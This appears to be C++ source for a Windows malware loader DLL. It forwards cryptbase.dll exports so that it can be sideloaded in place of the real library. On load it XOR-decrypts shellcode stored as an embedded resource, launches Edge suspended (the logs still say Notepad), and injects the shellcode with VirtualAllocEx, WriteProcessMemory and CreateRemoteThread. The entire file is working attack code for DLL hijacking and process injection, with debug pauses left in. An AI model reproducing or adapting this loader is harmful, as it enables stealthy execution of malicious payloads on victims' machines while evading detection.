#include <stdio.h>
#include <stdlib.h>
#include <iostream>
#include <windows.h>
#include <winternl.h>
#include <thread>
#include <random>
#include "resource.h"

#define _CRT_SECURE_NO_DEPRECATE
#pragma warning (disable : 4996)

#pragma comment(linker, "/export:SystemFunction001=C:\\Windows\\System32\\cryptbase.SystemFunction001,@1")
#pragma comment(linker, "/export:SystemFunction002=C:\\Windows\\System32\\cryptbase.SystemFunction002,@2")
#pragma comment(linker, "/export:SystemFunction003=C:\\Windows\\System32\\cryptbase.SystemFunction003,@3")
#pragma comment(linker, "/export:SystemFunction004=C:\\Windows\\System32\\cryptbase.SystemFunction004,@4")
#pragma comment(linker, "/export:SystemFunction005=C:\\Windows\\System32\\cryptbase.SystemFunction005,@5")
#pragma comment(linker, "/export:SystemFunction028=C:\\Windows\\System32\\cryptbase.SystemFunction028,@6")
#pragma comment(linker, "/export:SystemFunction029=C:\\Windows\\System32\\cryptbase.SystemFunction029,@7")
#pragma comment(linker, "/export:SystemFunction034=C:\\Windows\\System32\\cryptbase.SystemFunction034,@8")
#pragma comment(linker, "/export:SystemFunction036=C:\\Windows\\System32\\cryptbase.SystemFunction036,@9")
#pragma comment(linker, "/export:SystemFunction040=C:\\Windows\\System32\\cryptbase.SystemFunction040,@10")
#pragma comment(linker, "/export:SystemFunction041=C:\\Windows\\System32\\cryptbase.SystemFunction041,@11")

const char key[] = "Uoajs2@ahiushidasd";


void DebugLog(const char* msg, LPVOID ptr = nullptr) {
    SYSTEMTIME st;
    GetLocalTime(&st);
    printf("[%02d:%02d:%02d.%03d] [PID: %d] %s",
        st.wHour, st.wMinute, st.wSecond, st.wMilliseconds,
        GetCurrentProcessId(), msg);

    if (ptr) {
        printf(" [Pointer: 0x%p]", ptr);
    }
    printf("\n");
}

void PauseForDebug(const char* msg) {
    DebugLog(msg);
    std::cout << "Press Enter to continue...";
    std::cin.ignore();
}

void HexDump(const void* data, size_t size) {
    const unsigned char* p = (const unsigned char*)data;
    printf("Hex dump (%zu bytes):\n", size);
    for (size_t i = 0; i < size; ++i) {
        printf("%02X ", p[i]);
        if ((i + 1) % 16 == 0 || i == size - 1) {
            printf("\n");
        }
    }
}

void DecryptShellcode(BYTE* data, DWORD size) {
    //DebugLog("Starting shellcode decryption...");
    int keyLength = sizeof(key) - 1;

    //DebugLog("Shellcode before decryption:");
    HexDump(data, min(size, 32));

    for (DWORD i = 0; i < size; i++) {
        data[i] ^= key[i % keyLength];
    }

    //DebugLog("Shellcode after decryption:");
    HexDump(data, min(size, 32));
    //DebugLog("Shellcode decryption completed");
}

void InjectShellcodeIntoNotepad() {
    DebugLog("Starting shellcode injection process");

    STARTUPINFO si = { sizeof(si) };
    PROCESS_INFORMATION pi;

    if (!CreateProcess(L"C:\\Program Files (x86)\\Microsoft\\Edge\\Application\\msedge.exe", NULL, NULL, NULL, FALSE, CREATE_SUSPENDED, NULL, NULL, &si, &pi)) {
        DebugLog("[!] Failed to create notepad process!");
        return;
    }

    DebugLog("Notepad.exe created successfully (suspended)");
    DebugLog("Notepad process information:", pi.hProcess);
    printf("  Process ID: %d\n", pi.dwProcessId);
    printf("  Thread ID: %d\n", pi.dwThreadId);
    PauseForDebug("Notepad process created - check with Process Explorer");

    HMODULE hModule = NULL;
    if (!GetModuleHandleEx(GET_MODULE_HANDLE_EX_FLAG_FROM_ADDRESS, (LPCTSTR)InjectShellcodeIntoNotepad, &hModule)) {
        DebugLog("[!] Failed to get module handle!");
        return;
    }
    DebugLog("Module handle obtained:", hModule);
    PauseForDebug("Module handle fetched - ready to access resources");

    DebugLog("Locating resource...");
    HRSRC resHandle = FindResource(hModule, MAKEINTRESOURCE(IDR_SHELL1), L"SHELL");
    if (!resHandle) {
        DebugLog("[!] Resource not found!");
        return;
    }
    DebugLog("Resource found:", resHandle);

    DWORD resSize = SizeofResource(hModule, resHandle);
    HGLOBAL resData = LoadResource(hModule, resHandle);
    void* resPtr = LockResource(resData);

    if (!resPtr || resSize == 0) {
        DebugLog("[!] Failed to load resource data!");
        return;
    }

    DebugLog("Resource loaded successfully");
    printf("  Resource size: %d bytes\n", resSize);
    printf("  Resource pointer: 0x%p\n", resPtr);
    PauseForDebug("Resource loaded - ready to process");

    BYTE* pShellcode = (BYTE*)VirtualAlloc(0, resSize, MEM_COMMIT, PAGE_EXECUTE_READWRITE);
    if (pShellcode == NULL) {
        DebugLog("[!] Memory allocation failed!");
        return;
    }

    DebugLog("Memory allocated for shellcode:", pShellcode);
    printf("  Allocation size: %d bytes\n", resSize);
    PauseForDebug("Memory allocated - ready to copy shellcode");

    memcpy(pShellcode, resPtr, resSize);
    DebugLog("Shellcode copied to allocated memory");
    PauseForDebug("Shellcode copied - ready to decrypt");

    //DebugLog("Starting shellcode decryption...");
    DecryptShellcode(pShellcode, resSize);
    //PauseForDebug("Shellcode decrypted - ready to inject");

    LPVOID pRemoteShellcode = VirtualAllocEx(pi.hProcess, NULL, resSize, MEM_COMMIT | MEM_RESERVE, PAGE_EXECUTE_READWRITE);
    if (!pRemoteShellcode) {
        //DebugLog("[!] Failed to allocate memory in target process!");
        return;
    }

    DebugLog("Memory allocated in Notepad process:", pRemoteShellcode);
    printf("  Allocation size: %d bytes\n", resSize);
    PauseForDebug("Remote memory allocated - ready to write shellcode");

    SIZE_T bytesWritten = 0;
    if (!WriteProcessMemory(pi.hProcess, pRemoteShellcode, pShellcode, resSize, &bytesWritten)) {
        //DebugLog("[!] Failed to write shellcode to Notepad process!");
        return;
    }

    DebugLog("Shellcode written to Notepad process");
    printf("  Bytes written: %zu/%d\n", bytesWritten, resSize);
    PauseForDebug("Shellcode written - ready to execute");

    DebugLog("Creating remote thread...");
    system("pause");
    HANDLE hThread = CreateRemoteThread(pi.hProcess, NULL, 0, (LPTHREAD_START_ROUTINE)pRemoteShellcode, NULL, 0, NULL);
    if (!hThread) {
        //DebugLog("[!] Failed to create remote thread!");
        return;
    }

    DebugLog("Remote thread created successfully:", hThread);
    printf("  Thread ID: %d\n", GetThreadId(hThread));
    PauseForDebug("Remote thread created - shellcode executing");

    DebugLog("Waiting for shellcode execution to complete...");
    //WaitForSingleObject(hThread, INFINITE);

    DWORD exitCode = 0;
    GetExitCodeThread(hThread, &exitCode);
    DebugLog("Shellcode execution completed");
    printf("  Exit code: 0x%08X\n", exitCode);

    CloseHandle(hThread);
    CloseHandle(pi.hThread);
    CloseHandle(pi.hProcess);

    VirtualFree(pShellcode, 0, MEM_RELEASE);
    //DebugLog("Injection process completed successfully");
    //PauseForDebug("EXITing....");
}

BOOL APIENTRY DllMain(HMODULE hModule,
    DWORD ul_reason_for_call,
    LPVOID lpReserved
)
{
    switch (ul_reason_for_call) {
    case DLL_PROCESS_ATTACH: {
        DebugLog("DLL attached to process");
        //Sleep(12000);
        InjectShellcodeIntoNotepad();
        break;
    }
    case DLL_THREAD_ATTACH:
    case DLL_THREAD_DETACH:
    case DLL_PROCESS_DETACH:
        break;
    }
    return TRUE;
} 
